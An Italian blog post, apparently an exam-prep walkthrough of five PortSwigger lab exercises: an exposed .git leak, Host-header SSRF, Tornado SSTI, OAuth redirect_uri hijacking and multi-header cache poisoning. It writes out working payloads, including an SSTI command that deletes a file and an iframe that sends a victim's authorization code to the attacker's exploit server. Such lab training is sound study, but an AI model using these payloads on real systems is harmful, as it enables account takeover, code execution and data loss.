---
layout: post
title: "Il bug che nessuno scanner nomina: cinque roll a freddo e una directory che nessuno linka"
date: 2026-12-01
categories: [web-security, walkthrough]
tags: [portswigger, bscp, mystery-lab, burp-suite, information-disclosure, ssrf, host-header, ssti, oauth, web-cache-poisoning, identification]
excerpt: "Altri cinque roll a freddo sul Mystery Lab vero di PortSwigger. Quattro li ha nominati un tool o li ho riconosciuti a vista — l'hit Collaborator dello Scanner, l'header unkeyed di Param Miner, un code context che avevo già incontrato. Ma quello che mi ha preso più tempo e insegnato di più è l'unico per cui nessuno scanner ha una firma: una pagina minima con un solo form email che era puro depistaggio, e il bug vero in una directory `.git` che il sito non linka da nessuna parte, committata e poi 'cancellata' da qualcuno convinto che cancellata volesse dire sparita."
lang: it
page_id: the-one-no-scanner-names
permalink: /posts/the-one-no-scanner-names/
---

Un login e un form "update email". Era tutta lì, la pagina. Ho passato più tempo di quanto ammetterò a stuzzicare quel campo email — cambiando l'indirizzo con quello di un altro utente, togliendo il CSRF token, sparandoci dentro un payload XSS — perché quando un lab ti dà esattamente una cosa da toccare, decidi in silenzio che *quella* dev'essere il bug. Non lo era. Il form era un depistaggio, e la vulnerabilità vera non stava sulla pagina. Stava in una directory che il sito non linka da nessuna parte, committata da qualcuno e poi "cancellata" nel commit successivo da qualcuno convinto che *cancellata* volesse dire *sparita*. Quel divario — tra l'unica superficie che la UI ti mostra e le superfici che nessuno pubblicizza — è tutto questo post.

È la terza sessione a freddo sul [Mystery Lab]({% post_url 2026-11-29-prima-sessione-mystery-lab-vera %}) vero di PortSwigger: nessun filtro sullo step, nessun indizio sul topic, obiettivo nascosto al caricamento, casuale su tutti gli stage. Cinque roll. La [prima sessione]({% post_url 2026-11-29-prima-sessione-mystery-lab-vera %}) era sul nominare lo *stage* senza che nessuno me lo dicesse; la [seconda]({% post_url 2026-11-30-lasciar-guidare-lo-strumento %}) su come, una volta che lo Scanner nomina lo stage in modo affidabile, la skill scende alla variante. Questa ne ha affilata una terza, ed è leggermente umiliante: quattro di questi cinque sono stati nominati in fretta — dallo Scanner, da Param Miner, o a vista perché avevo già incontrato il pattern — e l'unico che mi ha davvero messo alla prova è quello per cui *nessun tool ha una firma*. Tutta la sessione è vissuta nel contrasto tra questi due tipi di identificazione.

## Scoreboard

| # | Lab | Stage | Interattivo? | Nominato da | La lettura a freddo |
|---|---|---|---|---|---|
| 1 | Information disclosure nella version-control history (`.git` esposto) | 1 | No | Io — un'intuizione, nessun tool l'ha toccato | Un login, un form email → ho forzato il form a essere il bug; non era sulla pagina |
| 2 | Routing-based SSRF via header `Host` | 1 | No | Scanner (out-of-band, Collaborator) | Un nudo header `Host` *era* la superficie d'attacco |
| 3 | SSTI in code context (Tornado) | 3 | No | A vista (la feature del profilo l'ha nominato) | `user.name` era modificabile → la preferenza di visualizzazione lo mangiava come oggetto del template |
| 4 | OAuth account hijacking via `redirect_uri` | 2 | Sì | A vista (la danza OAuth) | Cambio `redirect_uri`, nessun errore → redirige dove dico io |
| 5 | Web cache poisoning con header multipli | 1 | Sì | Param Miner (`X-Forwarded-Scheme` unkeyed) | Un header innesca un redirect, un secondo lo dirige |

Tre di questi cinque finiscono allo stesso modo — loggato come administrator, a eliminare `carlos` da un pannello admin — raggiunti attraverso tre foothold completamente diversi. Tienilo a mente; è il secondo filo del post.

## La sessione

### Roll 1 — La directory che nessuno linka (information disclosure nella version-control history)

Ecco la versione onesta: mi sono bloccato. La pagina aveva un login e una sola funzione "update email", e basta — nessun catalogo prodotti da fuzzare, nessun campo commento, nessuna barra di ricerca. Così ho fatto quello che la superficie minima ti costringe a fare: ho deciso che il form email fosse il lab e gli ho tirato addosso tutto. Cambiare l'email di un altro, togliere il CSRF token per testare una CSRF, iniettare `"><script>` per una stored XSS. Niente. Il form funzionava esattamente come progettato, che è la risposta più frustrante che un form possa darti, perché "funziona" e "qui non c'è nessun bug" sembrano identici da fuori.

Poi il cambio di cornice — ed è il cambio di cornice da interiorizzare, non il payload. **Superficie minima non vuol dire che il bug sia nell'unica cosa che vedi. Di solito vuol dire che il bug è in qualcosa che *non* vedi.** La UI visibile non è la superficie d'attacco; è la parte della superficie d'attacco che gli sviluppatori hanno scelto di mostrarti. Così ho smesso di interrogare il form e ho iniziato a chiedermi cos'è deployato accanto a lui che la UI non linka. La prima ipotesi è costata una richiesta:

```bash
curl -s https://TARGET.web-security-academy.net/.git/HEAD
# ref: refs/heads/master   ← tutta la diagnosi
```

Una directory `.git`, servita raw su HTTP. Quella singola risposta è il lab. Se la cartella `.git` è accessibile via web, lo è l'intera repository — ogni commit, ogni file, ogni file *cancellato*, perché cancellare qualcosa in un commit successivo non lo rimuove dalla history. Ho tirato giù tutto:

```bash
wget -r https://TARGET.web-security-academy.net/.git/
```

Poi ho aperto la working copy in **git-cola** e ho camminato nella history. Ed eccola, in un commit che un commit precedente aveva "ripulito": una password administrator, rimossa dall'albero corrente ma piantata per sempre nel diff.

```
admin password: npprh26n0zydivhb91lr
```

Login come `administrator` con quella, pannello admin, elimino `carlos`. **Stage 1, non interattivo.** Nessuna vittima, nessun exploit server — solo credenziali che qualcuno ha committato credendo di averle cancellate. E nessun tool, nemmeno: niente l'ha segnalato, niente me l'ha suggerito. L'idea di andare a cercare il `.git` è stata mia — l'unica mossa di tutta la sessione uscita dalla mia testa e non da un pannello dello scanner. La piccola, genuina soddisfazione qui non era l'exploit, che è banale; era il momento in cui la *mia* intuizione ha ripagato, dopo venti minuti a martellare un form che non è mai stato il bersaglio. È la sensazione su cui ha girato tutta la sessione, ed è arrivata dall'*abbandonare* la superficie ovvia, non dal conquistarla.

La lezione d'esame è netta ed è quella che nessuno scanner ti insegna, perché **nessuno scanner ha una firma affidabile per "qualcuno ha committato un segreto e lo ha cancellato".** Un active scan di Burp su quella pagina non trova niente, perché la vulnerabilità non è un sink che risponde a un payload — è un file che esiste a un path che devi *indovinare*. La contro-skill è una breve checklist mentale di superfici invisibili che testi a mano nel momento in cui la superficie visibile si prosciuga: `/.git/`, `/.svn/`, `/.DS_Store`, file di backup (`.bak`, `~`, `.old`, `.swp`), `robots.txt`, `/sitemap.xml`, source map (`.js.map`). Nessuno di questi è linkato; tutti leakano. Quando un lab Stage 1 ti dà quasi niente su cui cliccare, quel vuoto *è* l'indizio.

### Roll 2 — L'header è la superficie d'attacco (routing-based SSRF via `Host`)

Un'altra pagina scarna, ma stavolta sono andato dallo Scanner per primo invece di dimenarmi. Un active scan completo su `GET /` è tornato con un finding out-of-band:

> **External service interaction (HTTP)** — su `/product`, confermato da un hit Collaborator.

La conferma è tutto il punto dell'andare out-of-band: imposto l'header `Host` al mio dominio Collaborator e il server *fa davvero una richiesta verso di lui*.

```http
GET / HTTP/1.1
Host: COLLAB-ID.oastify.com
```

Il mio Collaborator ha loggato la richiesta in ingresso, e questo dimostra qualcosa di specifico e pericoloso: un front-end davanti all'app sta instradando le richieste **in base all'header `Host`, senza validarlo.** Non è la SSRF che tutti immaginano — non c'è nessun parametro `?url=`, nessuna feature applicativa che recupera un link. La primitiva SSRF è l'*infrastruttura*: il reverse proxy si comporta come un open proxy verso la rete interna, e l'header `Host` — l'header più ignorato della richiesta — è tutta la superficie d'attacco. È il tell di identificazione da portarti in esame: **un header `Host` che produce un'interazione out-of-band è routing-based SSRF**, e significa che il front-end si collegherà ovunque gli dici.

Dove puntarlo? Un pannello admin che esiste solo sulla rete interna, nel range privato `192.168.0.0/24`. Non sapevo l'ultimo ottetto, quindi ho lasciato che lo trovasse Intruder — `Host: 192.168.0.1` fino a `192.168.0.255`, cercando quello che risponde `200` con contenuto admin:

```
192.168.0.15  →  200, interfaccia admin
```

Poi il colpo finale. Tengo `Host: 192.168.0.15` (così il front-end mi instrada al pannello interno) ma cambio la request line nell'endpoint di delete del pannello — perché l'instradamento lo decide il `Host`, mentre il path viene inoltrato tale e quale alla macchina interna:

```http
POST /admin/delete HTTP/2
Host: 192.168.0.15
Content-Type: application/x-www-form-urlencoded
Content-Length: 53

csrf=6gRD7FBPSVxqIgZNhNIIErVxAh2fobTu&username=carlos
```

**Stage 1, non interattivo.** Un rabbit hole da segnalare: il pannello interno ha una *sua* CSRF protection, quindi devi prima fare `GET` del pannello, prelevare il `csrf` token dalla sua risposta, e includerlo nella delete. Dimenticalo e prendi un `400`, e la conclusione sbagliata facile è "ho trovato l'IP sbagliato" quando l'IP era giusto fin dall'inizio. Il token non è il bug — è un passo dentro lo sfruttamento del bug.

### Roll 3 — La feature ha nominato il bug (SSTI in code context)

Le credenziali hanno funzionato stavolta, quindi il bug era dietro il login. Il tell non è stato uno scan — è stata una feature. Sulla mia pagina account potevo modificare `user.name`, e c'era una preferenza di visualizzazione che controllava se i commenti mostravano il mio username o il mio nome completo. Nel momento in cui ho visto un valore controllato dall'utente *riferito per nome* dentro un template renderizzato, ho smesso di ragionare e ho lanciato l'unico probe che chiude la questione:

```
blog-post-author-display=user.name}}{% raw %}{{7*7}}{% endraw %}&csrf=...
```

Il commento ha renderizzato `49`. Non `7*7`, non `{% raw %}{{7*7}}{% endraw %}` — il *risultato*. Il server ha valutato il mio input, quindi è **server-side template injection**. E il `}}` all'inizio del payload è il dettaglio che nomina la variante esatta: il mio valore non atterra in testo libero, atterra *dentro un'espressione del template già esistente* come `{% raw %}{{ user.name }}{% endraw %}`. È **code context** — non apro io le parentesi, devo *chiudere* quelle già lì (`user.name}}`) prima che la mia espressione venga parsata. Il test `}}{% raw %}{{7*7}}{% endraw %}→49` è il probe universale per l'SSTI, ma in code context il `{% raw %}{{7*7}}{% endraw %}` nudo da solo non fa nulla; se non scatta, rompi il contesto circostante prima di scartare la vuln.

L'engine è caduto fuori dalla sintassi dell'exploit. Questo payload:

```
blog-post-author-display=user.name}}{% raw %}{% import os %}{% endraw %}{% raw %}{{os.system('rm /home/carlos/morale.txt')}}{% endraw %}
```

è **Tornado** (Python) — `{% raw %}{% import os %}{% endraw %}` è la sua sintassi di statement, e nessun altro engine comune importa un modulo così. Quindi l'identificazione è una lettura a due livelli: `}}→49` dice *SSTI in code context*, e `{% raw %}{% import %}{% endraw %}` dice *Tornado*, ed è la seconda lettura a scegliere il payload per l'RCE. Una richiesta, `morale.txt` sparito. **Stage 3, non interattivo** — riconosciuto a vista perché il pool finito continua a passarmi contesti che ho già incontrato.

### Roll 4 — Cambia un parametro, nessun errore (OAuth account hijacking via `redirect_uri`)

Questo ha annunciato la sua famiglia prima che testassi qualsiasi cosa: un flusso di login che rimbalza attraverso un authorization server separato, con `client_id`, `redirect_uri`, `response_type`, `scope` nella query string. Quella danza è **OAuth**, e OAuth è una categoria che identifichi all'istante e poi devi restringere, perché la famiglia è larga. L'ho ristretta con una singola modifica: ho cambiato `redirect_uri` con un dominio che non era quello del client, e l'authorization server **non ha dato errore — ha rediretto lì comunque.** Quel non-errore è il finding. Un authorization server che accetta un `redirect_uri` arbitrario consegnerà il `code` di autorizzazione della vittima a qualunque URL io nomini.

La richiesta `/auth` reale mi ha detto il resto:

```http
GET /auth?client_id=f1jo7rhoyxa9szm3i7zgd&redirect_uri=https://CLIENT/oauth-callback&response_type=code&scope=openid%20profile%20email
Host: oauth-SERVER-ID.oauth-server.net
```

`response_type=code` → è l'authorization-code flow, e il `code` è ciò che sto rubando. La consegna è un `<iframe>` ospitato sull'exploit server, con l'unico parametro cambiato — `redirect_uri` puntato verso *me*:

```html
<iframe src="https://oauth-SERVER-ID.oauth-server.net/auth?client_id=f1jo7rhoyxa9szm3i7zgd&redirect_uri=https://EXPLOIT-ID.exploit-server.net&response_type=code&scope=openid%20profile%20email"></iframe>
```

La vittima — già loggata sul provider OAuth — carica la pagina, l'iframe fa partire in silenzio il flusso, il provider conia un `code`, e visto che `redirect_uri` non è validato manda quel `code` nel **log di accesso** del mio exploit server invece che al client vero. Lo leggo dal log e lo rigioco una volta sola contro il callback legittimo:

```
https://CLIENT.web-security-academy.net/oauth-callback?code=awbuM1f2e3uUR0QQFqfvUCwswWJog2ovvuvr_7FtqQt
```

Questo completa il flusso *come la vittima* — sono loggato come admin, ed elimino `carlos`. **Stage 2, interattivo.** Due cose che fanno fallire il lab in silenzio: un `code` di autorizzazione è monouso, quindi se lo testi tu prima che la vittima abbocchi, o lo rigiochi due volte, è bruciato — consegna, prendi un code *fresco* dal log, usalo una volta sola; e il `redirect_uri` nell'iframe deve combaciare con quello con cui rigiochi, fino allo slash finale.

### Roll 5 — Un header innesca, un secondo dirige (web cache poisoning con header multipli)

L'ultimo roll aveva una cache davanti — header `X-Cache`, `Age` e `Cache-Control` sulle risposte — che ti mette su un terreno da web cache poisoning: la domanda diventa *c'è un input unkeyed che posso riflettere in una risposta cachata?* Ho lasciato la caccia all'header a **Param Miner** invece di indovinare a mano:

```
Identified parameter: x-forwarded-scheme
```

Un header unkeyed, e da solo sembrava mezzo bug — finché non ho testato cosa *fa*. Impostare `X-Forwarded-Scheme` a qualsiasi cosa che non sia `https` fa pensare all'app che tu sia su HTTP in chiaro e le fa emettere un redirect verso la versione HTTPS — e quel redirect ricostruisce l'URL usando un *secondo* header, `X-Forwarded-Host`, per la destinazione:

```http
GET /?cb=123 HTTP/2
Host: TARGET.web-security-academy.net
X-Forwarded-Host: example.com
X-Forwarded-Scheme: nothttps
```

```http
HTTP/2 302 Found
Location: https://example.com/?cb=123
Cache-Control: max-age=30
X-Cache: miss
```

Ecco tutta la primitiva, ed è un bug a *due header*: `X-Forwarded-Scheme` **innesca** il redirect, `X-Forwarded-Host` lo **dirige**. E la risposta è cachabile (`X-Cache`, `max-age=30`), quindi posso far servire alla cache il mio redirect a tutti.

Qui ho quasi risolto la cosa sbagliata — ed è la trappola d'esame che vale tutto il roll. Il mio primo avvelenamento puntava a `GET /`, la home stessa. Si è cachata benissimo (`X-Cache: hit`), ed era inutile: redirigere una *navigazione top-level* verso il mio exploit server rimanda solo la vittima sul mio sito — nessun codice gira nell'origine del target, nessun cookie rubato, lab non risolto. Il fix è avvelenare lo **script che la home importa**, non la pagina. Redirigere una navigazione è un redirect; redirigere un fetch di `<script src>` è una *XSS*, perché il browser scarica ed esegue il mio JavaScript nell'origine del target. Così ho puntato l'avvelenamento su `/resources/js/tracking.js`:

```http
GET /resources/js/tracking.js HTTP/2
Host: TARGET.web-security-academy.net
X-Forwarded-Host: EXPLOIT-ID.exploit-server.net
X-Forwarded-Scheme: nothttps
```

```http
HTTP/2 302 Found
Location: https://EXPLOIT-ID.exploit-server.net/resources/js/tracking.js
X-Cache: hit
```

Con `alert(document.cookie)` ospitato a quell'esatto path sull'exploit server (servito come `application/javascript`, o il browser lo recupera e si rifiuta di eseguirlo), la chain si chiude: la vittima carica la home → il browser chiede `tracking.js` → riceve il `302` cachato → esegue il mio script nell'origine del target. **Stage 1, interattivo.** Il rabbit hole oltre l'errore pagina-vs-script è l'orologio: `max-age=30` vuol dire che l'avvelenamento muore in trenta secondi, quindi ri-avveleni la risorsa, confermi `X-Cache: hit`, e consegni alla vittima *subito* — una cache stantìa è il motivo silenzioso per cui un avvelenamento "funzionante" non fa niente.

## Il pattern

La lezione della sessione scorsa era che, una volta che lo Scanner nomina lo stage, la skill scende alla variante. Questa sessione ha aggiunto il layer sotto *quello*: **alcuni bug non hanno una firma che nessun tool possa nominare, e sono quelli che separano un operatore di scanner da un practitioner.** Quattro di questi cinque sono stati nominati in fretta — l'hit Collaborator dello Scanner (Roll 2), una feature che pubblicizzava il proprio oggetto del template (Roll 3), l'inconfondibile danza OAuth (Roll 4), l'header unkeyed di Param Miner (Roll 5). Il quinto — il Roll 1, il leak del `.git` — è quello che mi ha incastrato per venti minuti, e nessun active scan, nessun giro di Param Miner, nessun probe Collaborator lo avrebbe mai trovato, perché non è un sink che risponde a un payload. È un *file a un path che devi pensare a chiedere*. I bug nominati dai tool mi hanno dato ripetizioni; quello non-nominabile mi ha dato la lezione vera.

Il secondo filo è un'osservazione più quieta che salta fuori solo vedendo cinque roll uno accanto all'altro: **tre dei cinque sono finiti nello stesso posto — administrator, a eliminare `carlos` — raggiunti per tre strade non collegate.** Il Roll 1 ci è arrivato con credenziali prese dalla git history. Il Roll 2 instradando una richiesta a un pannello admin interno attraverso l'header `Host`. Il Roll 4 rubando il code OAuth di una vittima. Stessa destinazione, tre foothold che non condividono niente. È una cornice utile per l'esame: l'obiettivo ("diventa admin ed elimina l'utente") è fisso e noioso; la *strada* è tutta la varietà, e dovresti catalogare strade, non obiettivi.

Il terzo filo riguarda la trappola che è comparsa due volte in vesti diverse: **la superficie ovvia è un depistaggio.** Nel Roll 1 la superficie ovvia era il form email, e il bug stava in una directory che la UI non linka. Nel Roll 5 il bersaglio ovvio era la home, e l'exploit ha funzionato solo quando ho avvelenato lo script che importa. Entrambe le volte il primo istinto puntava un layer troppo in superficie, ed entrambe le volte il fix è stato la stessa mossa — chiedere cosa sta *accanto* o *sotto* alla cosa che la pagina ti sta mostrando.

## Esame e campo

**I tell di identificazione, dal più veloce.** Una pagina Stage 1 con quasi niente su cui cliccare non è un vicolo cieco — il vuoto è l'indizio, e la mossa è una spazzata a mano delle superfici invisibili: `/.git/`, `/.svn/`, backup (`.bak`/`~`/`.old`), source map, `robots.txt`. Un header `Host` che produce un hit out-of-band è routing-based SSRF; puntalo su `192.168.0.0/24` e lascia che Intruder trovi il pannello interno. Un valore controllato dall'utente riferito *per nome* dentro un template renderizzato è SSTI — provalo con `}}{% raw %}{{7*7}}{% endraw %}` (il `}}` conta, perché code context vuol dire che prima devi uscire dal contesto), poi leggi l'engine dalla sintassi dell'exploit (`{% raw %}{% import %}{% endraw %}` è Tornado). Un flusso OAuth dove cambiare `redirect_uri` non dà errore è account hijacking — ruba il `code` dal log dell'exploit server, rigiocalo una volta. E una cache con `X-Forwarded-Scheme` unkeyed è la variante di poisoning a due header: un header innesca il redirect, l'altro lo dirige.

**Nessun tool ha una firma per un segreto committato.** È il punto d'esame che sottolineerei. Lo Scanner di Burp trova sink — cose che rispondono diversamente a un payload. Non trova una password che qualcuno ha committato e cancellato, una cartella `.git` lasciata leggibile da tutti, un file di backup a un nome indovinabile, perché nessuno di questi risponde a un probe. Quando lo Scanner torna vuoto su un lab Stage 1 scarno, non è "nessun bug" — è "il bug non è un sink", e la mossa successiva è content discovery a mano, non uno scan più grosso.

**Interattivo o no.** Tre di questi cinque erano non interattivi — il leak `.git`, la routing SSRF, l'SSTI — che è il profilo che vuoi sotto l'orologio, perché nulla aspetta una vittima. I due che hanno avuto bisogno di una vittima (OAuth, cache poisoning) hanno entrambi una trappola di freschezza: un `code` monouso e una cache da 30 secondi. Per entrambi la disciplina è la stessa — prepara tutto, conferma che la primitiva è viva *adesso*, poi consegna, perché un artefatto stantìo fa sembrare rotto un exploit corretto.

**Cataloga strade, non obiettivi.** Tre roll hanno eliminato `carlos` da admin per tre foothold non collegati. Gli obiettivi dell'esame si ripetono; i foothold sono la varietà. Studia le strade d'ingresso.

## Cosa viene dopo

L'ultima sessione dicevo che la metrica successiva era "una volta che lo Scanner nomina la categoria, quanto pulito possiedo la variante?". Questa sessione ha risposto per quattro su cinque — e poi me ne ha passato un quinto che lo Scanner non nomina affatto, e quello punta al gap vero. Quindi le prossime sessioni cacceranno di proposito i lab Stage 1 *non scansionabili*: information disclosure, quelli dove la vittoria è content discovery e leggere ciò che è esposto, non weaponizzare un sink. Voglio che la spazzata a mano delle superfici invisibili sia automatica quanto lo è già il riflesso `}}{% raw %}{{7*7}}{% endraw %}` — la mossa a cui arrivo nell'istante in cui una pagina non mi dà niente, invece che venti minuti dentro il martellare l'unico form che mi dà. Quando "lo Scanner non ha trovato niente" innescherà una caccia metodica invece di un'alzata di spalle, prenoto l'esame.

## Takeaway

- Superficie d'attacco minima di solito vuol dire che il bug è in qualcosa che *non* vedi, non nell'unica cosa che vedi — quando una pagina scarna si prosciuga, spazza le superfici invisibili a mano (`/.git/`, `/.svn/`, backup, source map) prima di concludere che non c'è bug.
- Nessuno scanner ha una firma per un segreto committato-e-poi-cancellato: un `.git` servito su HTTP espone tutta la history, e `wget -r` + un client git legge password da commit che qualcuno credeva di aver cancellato.
- La routing-based SSRF non ha nessun parametro `?url=` — l'header `Host` è la superficie d'attacco; un hit out-of-band lo conferma, e il pannello admin interno è di solito a una spazzata di Intruder su `192.168.0.0/24` (non scordare di prelevare il suo CSRF token).
- Il web cache poisoning può aver bisogno di due header che lavorano insieme — uno per innescare un redirect, uno per dirigerlo — e l'avvelenamento va sullo *script* importato, non sulla pagina: redirigere una navigazione è innocuo, redirigere un `<script src>` è XSS.
- Tre roll sono arrivati a "admin, elimina carlos" per tre foothold non collegati (credenziali git, SSRF via header Host, code OAuth rubato): gli obiettivi dell'esame si ripetono, quindi cataloga le strade d'ingresso, non le destinazioni.

## Riferimenti utili

- [PortSwigger Web Security Academy: Information disclosure](https://portswigger.net/web-security/information-disclosure) · [SSRF](https://portswigger.net/web-security/ssrf) · [Server-side template injection](https://portswigger.net/web-security/server-side-template-injection) · [OAuth authentication](https://portswigger.net/web-security/oauth) · [Web cache poisoning](https://portswigger.net/web-security/web-cache-poisoning)
- [PortSwigger: Information disclosure in version control history](https://portswigger.net/web-security/information-disclosure/exploiting/lab-infoleak-in-version-control-history) · [Routing-based SSRF](https://portswigger.net/web-security/ssrf/lab-routing-based-ssrf) · [SSTI in code context](https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-code-context) · [OAuth account hijacking via redirect_uri](https://portswigger.net/web-security/oauth/lab-oauth-account-hijacking-via-redirect-uri) · [Web cache poisoning with multiple headers](https://portswigger.net/web-security/web-cache-poisoning/exploiting-design-flaws/lab-web-cache-poisoning-with-multiple-headers)
- [La seconda sessione a freddo — lasciar guidare lo strumento]({% post_url 2026-11-30-lasciar-guidare-lo-strumento %}) · [La prima sessione vera sul Mystery Lab]({% post_url 2026-11-29-prima-sessione-mystery-lab-vera %}) · [La ruota inizia a ripetersi]({% post_url 2026-11-19-la-ruota-inizia-a-ripetersi %}) · [Mystery Pool — lo strumento filtrato su cui mi sono allenato prima]({% post_url 2026-10-04-mystery-pool-strumento %})
- [botesjuan — Burp Suite Certified Practitioner Exam Study](https://github.com/botesjuan/Burp-Suite-Certified-Practitioner-Exam-Study) · [Le mie note per l'esame BSCP](https://github.com/matteo-brandolino/bscp-exam-notes)

*Tutte le tecniche mostrate sono state eseguite in un ambiente di laboratorio isolato (la Web Security Academy di PortSwigger). Attaccare sistemi che non possiedi o per cui non hai un'autorizzazione scritta è illegale nella maggior parte delle giurisdizioni.*
